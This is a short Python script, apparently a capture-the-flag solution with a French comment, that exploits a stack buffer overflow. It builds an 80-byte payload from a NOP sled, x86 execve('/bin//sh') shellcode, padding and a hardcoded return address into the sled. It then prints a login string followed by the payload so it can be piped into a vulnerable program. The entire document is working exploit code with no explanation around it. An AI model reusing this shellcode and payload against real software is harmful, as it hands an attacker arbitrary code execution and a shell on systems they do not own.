import struct
import sys
import time

raw_addr = 0xffffde00 #en plein milieu de notre nopsled 


ret_addr = struct.pack("<I", raw_addr)

shellcode = "\x90" * 40 + "\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80"

payload = shellcode + "A" * (80 - (len(shellcode))) + ret_addr


sys.stdout.write("dat_wil" + "\n")
sys.stdout.flush()
time.sleep(0.1)
sys.stdout.write(payload + "\n")
sys.stdout.flush()